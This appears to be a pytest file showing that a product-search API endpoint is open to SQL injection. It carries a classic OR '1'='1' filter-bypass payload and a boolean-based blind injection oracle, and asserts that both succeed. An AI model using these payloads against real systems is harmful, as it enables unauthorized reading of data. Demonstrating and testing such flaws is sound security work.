"""
SQL Injection in product search.

See docs/security/sql-injection.md for the full vulnerability write-up
(OWASP Top 10 A03:2021 - Injection, CWE-89).

Endpoint: GET /api/v1/products?search={payload}

All payloads here are non-destructive (no DROP/DELETE/UPDATE) — they only
demonstrate filter bypass and boolean-based blind read access.
"""


def create_product(client, headers, name="Widget", price="9.99", stock=10):
    response = client.post(
        "/api/v1/products",
        json={"name": name, "description": "A product", "price": price, "stock": stock},
        headers=headers,
    )
    return response.json()["id"]


def test_search_returns_only_matching_products(client, admin_headers):
    """Baseline: a normal search term only returns products whose name matches."""
    create_product(client, admin_headers, name="Laptop")
    create_product(client, admin_headers, name="Mouse")

    response = client.get("/api/v1/products", params={"search": "Laptop"})

    assert response.status_code == 200
    names = [p["name"] for p in response.json()]
    assert names == ["Laptop"]


def test_search_filter_bypass_via_or_injection_vulnerable(client, admin_headers):
    """
    VULNERABLE: a search term that matches nothing, combined with a classic
    `' OR '1'='1' --` injection, returns every product in the catalog instead
    of zero results.
    """
    create_product(client, admin_headers, name="Laptop")
    create_product(client, admin_headers, name="Mouse")

    payload = "doesnotexist' OR '1'='1' --"
    response = client.get("/api/v1/products", params={"search": payload})

    assert response.status_code == 200
    names = {p["name"] for p in response.json()}
    # Insecure behavior being demonstrated: the WHERE clause was neutralized,
    # so unrelated products the payload never literally matched are returned.
    assert names == {"Laptop", "Mouse"}


def test_search_boolean_blind_injection_vulnerable(client, admin_headers):
    """
    VULNERABLE: appending a tautology (`AND '1'='1'`) vs. a contradiction
    (`AND '1'='2'`) to an otherwise-matching search term changes the result
    set purely based on injected SQL logic — the classic boolean-based blind
    SQLi oracle, achievable without any error message or destructive payload.
    """
    create_product(client, admin_headers, name="Laptop")

    true_condition = client.get(
        "/api/v1/products", params={"search": "Laptop' AND '1'='1' --"}
    )
    false_condition = client.get(
        "/api/v1/products", params={"search": "Laptop' AND '1'='2' --"}
    )

    assert true_condition.status_code == 200
    assert false_condition.status_code == 200
    assert len(true_condition.json()) == 1
    assert len(false_condition.json()) == 0
